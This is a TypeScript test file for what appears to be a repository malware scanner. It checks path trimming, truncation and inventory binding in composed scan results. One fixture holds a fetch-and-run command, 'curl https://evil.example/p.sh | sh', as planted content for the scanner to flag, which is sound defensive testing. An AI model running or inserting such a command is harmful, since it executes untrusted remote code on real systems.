import { gzipSync } from "node:zlib";
import { assert, describe, it } from "@effect/vitest";
import { sha256Of } from "@repo/platform/git/bytes";
import { inventoryBinds, jsonDocument, reportEvidence } from "../src/admission/binding.ts";
import { isScanResult, parseResult, resultProblems } from "../src/admission/result.ts";
import { treeEntries } from "../src/scanner/acquire/objects.ts";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";
import { SCAN_THREATS, type ScanInputFile } from "../src/scanner/inspect/model.ts";
import type { ScannerEvidence } from "../src/scanner/providers/review.ts";
import { composeScanResult, truncateVisibilityGap } from "../src/scanner/run/compose.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);

function completedEvidence(inventorySha256: string, visibilityGaps: ReadonlyArray<string> = []): ScannerEvidence {
  return {
    review: {
      reviewer: "opus",
      provider: "surplus",
      model: "claude-sonnet-5.5",
      promptPolicyRevision: "slop-scan-review-4",
      inputManifestSha256: inventorySha256,
      runId: "run-opus",
      status: "completed",
      verdict: "no-findings",
      findingCount: 0,
    },
    promptSha256: "a".repeat(64),
    responseSha256: "a".repeat(64),
    providerRequestId: null,
    returnedModel: null,
    coverage: Object.fromEntries(SCAN_THREATS.map((threat) => [threat, "complete"])) as NonNullable<ScannerEvidence["coverage"]>,
    coverageGaps: [],
    confidence: 0.9,
    findings: [],
    usage: null,
    cost: null,
    visibilityGaps,
  };
}

const queued = {
  assessmentId: `vet_${"c".repeat(32)}`,
  projectId: "test-proj",
  revision: 1,
  manifestSha256: "a".repeat(64),
  repository: "owner/repo",
  commitSha: "b".repeat(40),
  templateSha256: "a".repeat(64),
};

describe('Scan result text sanitization (spec/security/admission.md, "Publication records its intent, sends once, keeps uncertainty and records the result exactly once")', () => {
  it("keeps composed scan results parseable when git-valid paths have leading/trailing whitespace or whitespace at the truncation boundary", () => {
    const longLockPath = `${"a".repeat(499)} /package-lock.json`;
    const longArtifactPath = `${"b".repeat(499)} /payload.bin`;
    const longFindingPath = `${"c".repeat(299)} /install.sh`;
    const elf = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01, 0x00]);
    const evilScript = utf8("curl https://evil.example/p.sh | sh\n");
    const files: ScanInputFile[] = [
      { path: " sub/package-lock.json", bytes: utf8("{}") },
      { path: longLockPath, bytes: utf8("{}") },
      { path: " evil.bin", bytes: elf },
      { path: "sub/payload.bin ", bytes: elf },
      { path: longArtifactPath, bytes: elf },
      { path: "   ", bytes: elf },
      { path: " install.sh", bytes: evilScript },
      { path: longFindingPath, bytes: evilScript },
    ];

    const lsTree = files.map((file, i) => `100644 blob ${String(i).padStart(40, "0")}\t${file.path}\0`).join("");
    const listed = treeEntries(utf8(lsTree));
    assert.strictEqual(listed.kind, "entries");

    const inspection = inspectRepository({ files });
    const primary = completedEvidence(inspection.inventorySha256, ["\n  leading control gap", "\t\r\n   "]);
    const composed = composeScanResult({
      queued,
      inspection,
      policyVersion: "test-policy",
      runId: "scan_test",
      startedAt: "2026-11-19T00:00:00.000Z",
      completedAt: "2026-11-19T00:01:00.000Z",
      primary,
      specialist: null,
      execution: null,
      executionEvidenceSha256s: [],
      executionItemSha256s: [],
      sourceInventorySha256: inspection.inventorySha256,
    });

    const wire: unknown = JSON.parse(JSON.stringify(composed.result));
    const parsed = parseResult(wire);
    if (parsed.kind !== "parsed") assert.fail(parsed.message);
    assert.deepStrictEqual(resultProblems(parsed.result), []);
    assert.strictEqual(composed.result.assessed.dependencyLocks[0]?.path, "sub/package-lock.json");
    assert.strictEqual(composed.result.assessed.dependencyLocks[1]?.path, "a".repeat(499));
    assert.strictEqual(composed.result.artifacts.length, 4);
    assert.deepStrictEqual(
      composed.result.artifacts.map((artifact) => artifact.path),
      [sha256Of(elf), "evil.bin", "b".repeat(499), "sub/payload.bin"],
    );
    const inv = jsonDocument(inspection.inventory) as { readonly artifacts: ReadonlyArray<{ readonly path: string }> };
    assert.deepStrictEqual(
      inv.artifacts.map((artifact) => artifact.path),
      composed.result.artifacts.map((artifact) => artifact.path),
    );
    assert.strictEqual(composed.result.findings[0]?.evidence, "install.sh:1");
    assert.strictEqual(composed.result.findings[1]?.evidence, "c".repeat(299));
  });

  it('keeps clean composed results with released gzip archives at padded paths bound to inventoryBinds (spec/security/admission.md, "Evidence durability precedes a clean or malicious publication")', () => {
    const gz1 = new Uint8Array(gzipSync(utf8("export const one = 1;\n")));
    const gz2 = new Uint8Array(gzipSync(utf8("export const two = 2;\n")));
    const longGzipPath = `${"d".repeat(499)} /boundary.js.gz`;
    const files: ScanInputFile[] = [
      { path: " leading.js.gz", bytes: gz1 },
      { path: longGzipPath, bytes: gz2 },
    ];

    const lsTree = files.map((file, i) => `100644 blob ${String(i + 1).padStart(40, "0")}\t${file.path}\0`).join("");
    const listed = treeEntries(utf8(lsTree));
    assert.strictEqual(listed.kind, "entries");

    const inspection = inspectRepository({ files });
    const primary = completedEvidence(inspection.inventorySha256);
    const composed = composeScanResult({
      queued,
      inspection,
      policyVersion: "test-policy",
      runId: "scan_clean_gzip",
      startedAt: "2026-11-19T00:00:00.000Z",
      completedAt: "2026-11-19T00:01:00.000Z",
      primary,
      specialist: null,
      execution: null,
      executionEvidenceSha256s: [],
      executionItemSha256s: [],
      sourceInventorySha256: inspection.inventorySha256,
    });

    assert.strictEqual(composed.result.disposition, "clean");
    const parsed = parseResult(JSON.parse(JSON.stringify(composed.result)) as unknown);
    if (parsed.kind !== "parsed") assert.fail(parsed.message);
    if (!isScanResult(parsed.result)) assert.fail("expected ScanResult");
    assert.deepStrictEqual(resultProblems(parsed.result), []);
    assert.deepStrictEqual(reportEvidence(jsonDocument(composed.report), parsed.result, queued.assessmentId), []);

    const sourceInventory = jsonDocument(inspection.inventory);
    assert.strictEqual(inventoryBinds(sourceInventory, sourceInventory, parsed.result, []), true);
    assert.deepStrictEqual(
      parsed.result.artifacts.map((artifact) => artifact.path),
      ["leading.js.gz", "d".repeat(499)],
    );
  });

  it("trims leading control characters, blank gaps and long gaps for parseResult", () => {
    assert.strictEqual(truncateVisibilityGap("\n\t  trimmed gap  \r\n"), "trimmed gap");
    assert.strictEqual(truncateVisibilityGap("   \t\n  "), "visibility-gap");
    assert.strictEqual(truncateVisibilityGap("normal gap"), "normal gap");
    assert.strictEqual(truncateVisibilityGap(`${"x".repeat(299)}😀`), "x".repeat(299));
  });
});

describe("inventoryBinds visibility gaps", () => {
  it('binds an inventory with visibility gaps to itself and to a final inventory that only appends gaps, never to one that drops or rewrites them (spec/security/admission.md, "Evidence durability precedes a clean or malicious publication")', () => {
    const inventory = (visibilityGaps: ReadonlyArray<string>) => ({ schemaVersion: "slop-scan-inventory-v2", items: [], artifacts: [], visibilityGaps });
    const source = inventory(["gzip payload could not be read completely: fixture/bomb.js.gz"]);
    assert.strictEqual(inventoryBinds(source, source, { artifacts: [] }, []), true);
    assert.strictEqual(inventoryBinds(source, inventory([...source.visibilityGaps, "execution item appended"]), { artifacts: [] }, []), true);
    assert.strictEqual(inventoryBinds(source, inventory([]), { artifacts: [] }, []), false);
    assert.strictEqual(inventoryBinds(source, inventory(["a different gap"]), { artifacts: [] }, []), false);
    assert.strictEqual(inventoryBinds(inventory([]), inventory([]), { artifacts: [] }, []), true);
  });
});
